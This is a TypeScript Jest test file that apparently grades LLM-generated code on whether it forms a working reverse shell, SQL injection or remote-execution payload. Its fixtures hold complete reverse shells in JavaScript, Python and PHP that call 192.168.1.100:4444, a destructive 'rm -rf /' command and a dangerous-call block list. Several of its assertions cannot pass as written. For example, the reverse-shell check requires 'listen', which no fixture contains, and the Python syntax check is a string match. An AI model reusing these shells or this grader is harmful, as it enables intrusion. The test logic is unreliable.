/**
 * Unit tests for LLM output validation mechanisms
 */

describe('LLM Output Validation', () => {
    
    // Validation functions
    const validationUtils = {
        // Validate code syntax
        validateSyntax: (code: string, language: string): boolean => {
            try {
                switch (language) {
                    case 'javascript':
                        // Basic JS syntax check
                        new Function(code);
                        return true;
                    case 'python':
                        // Basic Python syntax check (would use proper parser in production)
                        return !code.includes('SyntaxError') && !code.includes('IndentationError');
                    default:
                        // For other languages, basic validation
                        return code.length > 0 && 
                               !code.includes('undefined') && 
                               !code.includes('null pointer');
                }
            } catch (error) {
                return false;
            }
        },

        // Validate security constraints
        validateSecurity: (code: string): boolean => {
            const dangerousPatterns = [
                /eval\(/,
                /Function\(/,
                /execSync\(/,
                /child_process/,
                /fs\.writeFileSync\(/,
                /process\.exit\(/,
                /window\.location/,
                /document\.cookie/,
                /localStorage\.clear\(/
            ];

            return !dangerousPatterns.some(pattern => pattern.test(code));
        },

        // Validate payload functionality
        validateFunctionality: (code: string, payloadType: string): boolean => {
            const requiredPatterns: Record<string, RegExp[]> = {
                'reverse_shell': [/socket/, /connect/, /listen/],
                'sql_injection': [/select/i, /from/i, /where/i],
                'file_upload': [/multipart/, /form-data/, /write/],
                'rce': [/exec/, /system/, /spawn/]
            };

            const patterns = requiredPatterns[payloadType] || [];
            return patterns.every(pattern => pattern.test(code));
        },

        // Comprehensive validation
        validateLLMOutput: (code: string, language: string, payloadType: string) => {
            const errors: string[] = [];

            if (!validationUtils.validateSyntax(code, language)) {
                errors.push('Syntax validation failed');
            }

            if (!validationUtils.validateSecurity(code)) {
                errors.push('Security validation failed - dangerous patterns detected');
            }

            if (!validationUtils.validateFunctionality(code, payloadType)) {
                errors.push('Functionality validation failed - missing required patterns');
            }

            return {
                isValid: errors.length === 0,
                errors
            };
        }
    };

    test('validates JavaScript syntax correctly', () => {
        const validJS = 'function test() { return "hello"; }';
        const invalidJS = 'function test() { return ;';

        expect(validationUtils.validateSyntax(validJS, 'javascript')).toBe(true);
        expect(validationUtils.validateSyntax(invalidJS, 'javascript')).toBe(false);
    });

    test('validates Python syntax correctly', () => {
        const validPython = 'def test(): return "hello"';
        const invalidPython = 'def test() return "hello"';

        expect(validationUtils.validateSyntax(validPython, 'python')).toBe(true);
        expect(validationUtils.validateSyntax(invalidPython, 'python')).toBe(false);
    });

    test('detects dangerous security patterns', () => {
        const safeCode = 'console.log("hello");';
        const dangerousCode = 'eval("malicious code");';
        const dangerousCode2 = 'require("child_process").execSync("rm -rf /");';

        expect(validationUtils.validateSecurity(safeCode)).toBe(true);
        expect(validationUtils.validateSecurity(dangerousCode)).toBe(false);
        expect(validationUtils.validateSecurity(dangerousCode2)).toBe(false);
    });

    test('validates reverse shell functionality', () => {
        const validReverseShell = `
            const net = require('net');
            const client = new net.Socket();
            client.connect(4444, 'localhost', () => {
                process.stdin.pipe(client);
                client.pipe(process.stdout);
            });
        `;

        const invalidReverseShell = 'console.log("hello");';

        expect(validationUtils.validateFunctionality(validReverseShell, 'reverse_shell')).toBe(true);
        expect(validationUtils.validateFunctionality(invalidReverseShell, 'reverse_shell')).toBe(false);
    });

    test('validates SQL injection functionality', () => {
        const validSQLi = `
            const query = "SELECT * FROM users WHERE username = '" + input + "'";
            db.query(query, (err, results) => {
                if (err) throw err;
                console.log(results);
            });
        `;

        const invalidSQLi = 'console.log("hello");';

        expect(validationUtils.validateFunctionality(validSQLi, 'sql_injection')).toBe(true);
        expect(validationUtils.validateFunctionality(invalidSQLi, 'sql_injection')).toBe(false);
    });

    test('comprehensive LLM output validation', () => {
        // Test valid payload
        const validPayload = `
            // Simple reverse shell in JavaScript
            const net = require('net');
            const client = new net.Socket();
            
            client.connect(4444, '192.168.1.100', () => {
                console.log('Connected to server');
                process.stdin.pipe(client);
                client.pipe(process.stdout);
            });
            
            client.on('close', () => {
                console.log('Connection closed');
            });
        `;

        const validationResult = validationUtils.validateLLMOutput(
            validPayload, 
            'javascript', 
            'reverse_shell'
        );

        expect(validationResult.isValid).toBe(true);
        expect(validationResult.errors).toHaveLength(0);

        // Test invalid payload (dangerous patterns)
        const dangerousPayload = `
            eval("malicious code");
            require('child_process').execSync('rm -rf /');
        `;

        const dangerousResult = validationUtils.validateLLMOutput(
            dangerousPayload,
            'javascript',
            'reverse_shell'
        );

        expect(dangerousResult.isValid).toBe(false);
        expect(dangerousResult.errors).toContain('Security validation failed - dangerous patterns detected');

        // Test invalid payload (missing functionality)
        const incompletePayload = 'console.log("hello world");';

        const incompleteResult = validationUtils.validateLLMOutput(
            incompletePayload,
            'javascript', 
            'reverse_shell'
        );

        expect(incompleteResult.isValid).toBe(false);
        expect(incompleteResult.errors).toContain('Functionality validation failed - missing required patterns');
    });

    test('handles edge cases and error scenarios', () => {
        // Empty code
        const emptyResult = validationUtils.validateLLMOutput('', 'javascript', 'reverse_shell');
        expect(emptyResult.isValid).toBe(false);

        // Undefined code
        const undefinedResult = validationUtils.validateLLMOutput('undefined', 'javascript', 'reverse_shell');
        expect(undefinedResult.isValid).toBe(false);

        // Null code
        const nullResult = validationUtils.validateLLMOutput('null', 'javascript', 'reverse_shell');
        expect(nullResult.isValid).toBe(false);

        // Very long code
        const longCode = 'console.log("test");'.repeat(1000);
        const longResult = validationUtils.validateLLMOutput(longCode, 'javascript', 'reverse_shell');
        expect(longResult.isValid).toBe(false);
    });

    test('validates different programming languages', () => {
        // Test Python payload
        const pythonPayload = `
            import socket
            import subprocess
            
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect(('192.168.1.100', 4444))
            
            while True:
                command = s.recv(1024).decode()
                if command.lower() == 'exit':
                    break
                output = subprocess.getoutput(command)
                s.send(output.encode())
            
            s.close()
        `;

        const pythonResult = validationUtils.validateLLMOutput(
            pythonPayload,
            'python',
            'reverse_shell'
        );

        expect(pythonResult.isValid).toBe(true);

        // Test PHP payload
        const phpPayload = `
            <?php
            $sock = fsockopen('192.168.1.100', 4444);
            exec('/bin/sh -i <&3 >&3 2>&3');
            ?>
        `;

        const phpResult = validationUtils.validateLLMOutput(
            phpPayload,
            'php',
            'reverse_shell'
        );

        expect(phpResult.isValid).toBe(true);
    });
});